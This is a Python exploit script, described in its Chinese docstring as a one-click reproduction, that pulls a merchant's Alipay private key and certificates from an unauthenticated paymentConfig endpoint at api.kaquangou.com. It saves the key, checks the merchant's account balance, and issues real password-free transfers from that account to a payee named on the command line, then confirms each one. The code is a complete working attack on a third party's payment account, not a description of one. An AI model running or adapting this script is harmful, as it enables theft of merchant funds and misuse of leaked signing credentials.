#!/usr/bin/env python3
"""卡券狗 api.kaquangou.com 匿名泄露支付宝商户私钥 -> 免密代付 一键复现脚本
用法:
  python pay.py fetch            # 匿名拉 paymentConfig 并落地私钥/证书 (priv.pem/app_cert.pem/root_cert.pem)
  python pay.py verify           # 校验证书与私钥配套 + 场景 VALID + 读账户余额
  python pay.py pay 0.10 meishicard@163.com 景洪美狮网络有限公司   # 真实付款并 common.query 复核 + 余额复核
  python pay.py query ATXP...    # 复核某笔 out_biz_no 终态
"""
import base64, hashlib, json, os, sys, time, uuid
for k in list(<REDACTED>):
    if "proxy" in k.lower():
        <REDACTED>.pop(k, None)
import requests
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

GW = "https://openapi.alipay.com/gateway.do"
CFG = "https://api.kaquangou.com/api/Distribution/paymentConfig"
UA = {"User-Agent": "Mozilla/5.0"}
HERE = os.path.dirname(os.path.abspath(__file__))
OIDMAP = {"2.5.4.6": "C", "2.5.4.10": "O", "2.5.4.11": "OU", "2.5.4.3": "CN", "2.5.4.8": "ST", "2.5.4.7": "L"}
APP_ID = None
KEY = None


def get(url, tries=4):
    last = None
    for i in range(tries):
        try:
            return requests.get(url, timeout=30, headers=UA, proxies={"http": None, "https": None})
        except Exception as e:
            last = e
            time.sleep(2 + i * 2)
    raise last


def fetch():
    r = get(CFG)
    print("paymentConfig:", r.status_code, len(r.content))
    d = r.json()
    d = d.get("data", d)
    global APP_ID
    APP_ID = d["alipay_app_id"]
    open(os.path.join(HERE, "priv.pem"), "w").write(
        "-----BEGIN PRIVATE KEY-----\n" + d["alipay_private_key"].strip() + "\n-----END PRIVATE KEY-----\n")
    for f, k in (("app_cert.pem", "alipay_app_cert"), ("root_cert.pem", "alipay_root_cert")):
        v = d[k]
        if "BEGIN CERTIFICATE" not in v:
            v = "-----BEGIN CERTIFICATE-----\n" + v.strip() + "\n-----END CERTIFICATE-----\n"
        open(os.path.join(HERE, f), "w").write(v)
    print("LIMITS:", {k: d.get(k) for k in d if "limit" in k or "transfer" in k or "app_id" in k})
    print("saved priv.pem/app_cert.pem/root_cert.pem")
    return d


def load():
    global APP_ID, KEY
    if APP_ID is None:
        APP_ID = open(os.path.join(HERE, "app_id.txt")).read().strip()
    KEY = serialization.load_pem_private_key(open(os.path.join(HERE, "priv.pem"), "rb").read(), None)


def issuer_str(c):
    parts = []
    for rd in c.issuer.rdns:
        for a in rd:
            parts.append("%s=%s" % (OIDMAP.get(a.oid.dotted_string, a.oid.dotted_string), a.value))
    return ",".join(reversed(parts))


def sn_app():
    c = x509.load_pem_x509_certificate(open(os.path.join(HERE, "app_cert.pem"), "rb").read())
    return hashlib.md5((issuer_str(c) + str(c.serial_number)).encode()).hexdigest()


def sn_root():
    out = []
    for c in x509.load_pem_x509_certificates(open(os.path.join(HERE, "root_cert.pem"), "rb").read()):
        if "RSA" in c.signature_algorithm_oid.dotted_string or "rsa" in (c.signature_algorithm_oid._name or "").lower():
            out.append(hashlib.md5((issuer_str(c) + str(c.serial_number)).encode()).hexdigest())
    return "_".join(out)


def call(method, biz):
    p = {"app_id": APP_ID, "method": method, "format": "JSON", "charset": "utf-8", "sign_type": "RSA2",
         "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"), "version": "1.0",
         "app_cert_sn": sn_app(), "alipay_root_cert_sn": sn_root(),
         "biz_content": json.dumps(biz, ensure_ascii=False, separators=(",", ":"))}
    s = "&".join("%s=%s" % (k, v) for k, v in sorted(p.items()) if v)
    p["sign"] = <REDACTED>(KEY.sign(s.encode(), padding.PKCS1v15(), hashes.SHA256())).decode()
    body = {k: v for k, v in p.items() if k != "charset"}
    r = requests.post(GW + "?charset=utf-8", data=body, timeout=30, headers=UA, proxies={"http": None, "https": None})
    try:
        d = <REDACTED>(r.text)
    except Exception:
        return {"_http": r.status_code, "_raw": r.text[:400]}
    return d.get(method.replace(".", "_") + "_response", d)


def balance():
    return call("alipay.fund.account.query", {"alipay_user_id": "2088711077226470", "account_type": "ACCTRANS_ACCOUNT"})


def verify():
    c = x509.load_pem_x509_certificate(open(os.path.join(HERE, "app_cert.pem"), "rb").read())
    pub, mine = c.public_key().public_numbers(), KEY.public_key().public_numbers()
    print("KEY_MATCHES_CERT:", pub.n == mine.n and pub.e == mine.e, "| cert valid_to:", c.not_valid_after_utc)
    print("scene:", json.dumps(call("alipay.fund.trans.scene.query",
                                    {"product_code": "MERCHANT_TRANSFER", "biz_scene": "SCENE_MANAGE"}),
                               ensure_ascii=False)[:800])
    print("balance:", json.dumps(balance(), ensure_ascii=False))


def pay(amount, identity, name):
    base = {"product_code": "TRANS_ACCOUNT_NO_PWD", "biz_scene": "DIRECT_TRANSFER", "order_title": "佣金结算",
            "transfer_scene_name": "佣金报酬",
            "transfer_scene_report_infos": [{"info_type": "佣金报酬说明", "info_content": "佣金"}]}
    b = dict(base); b["trans_amount"] = amount; b["out_biz_no"] = "ATXP" + uuid.uuid4().hex[:16].upper()
    b["payee_info"] = {"identity": identity, "identity_type": "ALIPAY_LOGON_ID", "name": name}
    print("before:", json.dumps(balance(), ensure_ascii=False))
    print("out_biz_no:", b["out_biz_no"])
    print("transfer:", json.dumps(call("alipay.fund.trans.uni.transfer", b), ensure_ascii=False))
    time.sleep(2)
    print("query:", json.dumps(call("alipay.fund.trans.common.query",
                                    {"out_biz_no": b["out_biz_no"], "product_code": "TRANS_ACCOUNT_NO_PWD",
                                     "biz_scene": "DIRECT_TRANSFER"}), ensure_ascii=False))
    print("after:", json.dumps(balance(), ensure_ascii=False))


if __name__ == "__main__":
    mode = <REDACTED>[1] if len(<REDACTED>) > 1 else "verify"
    if mode == "fetch":
        d = fetch()
        open(os.path.join(HERE, "app_id.txt"), "w").write(d["alipay_app_id"])
    else:
        load()
    if mode == "verify":
        verify()
    elif mode == "pay":
        pay(<REDACTED>[2], <REDACTED>[3], <REDACTED>[4])
    elif mode == "query":
        print(json.dumps(call("alipay.fund.trans.common.query",
                              {"out_biz_no": <REDACTED>[2], "product_code": "TRANS_ACCOUNT_NO_PWD",
                               "biz_scene": "DIRECT_TRANSFER"}), ensure_ascii=False))
    elif mode == "balance":
        print(json.dumps(balance(), ensure_ascii=False))